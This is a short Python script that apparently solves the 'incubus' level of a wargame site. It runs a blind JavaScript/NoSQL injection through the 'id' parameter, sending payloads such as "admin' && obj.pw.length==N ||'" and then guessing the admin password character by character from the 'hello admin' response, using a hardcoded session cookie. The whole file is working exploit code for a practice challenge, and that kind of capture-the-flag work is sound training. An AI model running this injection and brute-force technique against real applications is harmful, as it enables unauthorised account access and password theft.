import requests
import string

url = "https://los.rubiya.kr/chall/incubus_3dff9ce783c9f574edf015a7b99450d7.php"

def req(id, pw=''):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID':'raf4svd9bun5g2r0sr3r9fh23v'})

    return res.text

def leak(payload):
    resp = req(f"admin' && {payload} ||'")

    return "hello admin" in resp.lower()

length = 0

while True:
    print("Trying:", length)

    if leak(f"obj.pw.length=={length}"):
        print("Length:", length)
        break
    
    length += 1

pw = ''
charset = string.digits + string.ascii_lowercase

while len(pw) < length:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f'obj.pw[{len(pw)}]=="{char}"'):
            pw += char
            break

if "clear" in req('', pw).lower():
    print("> Success")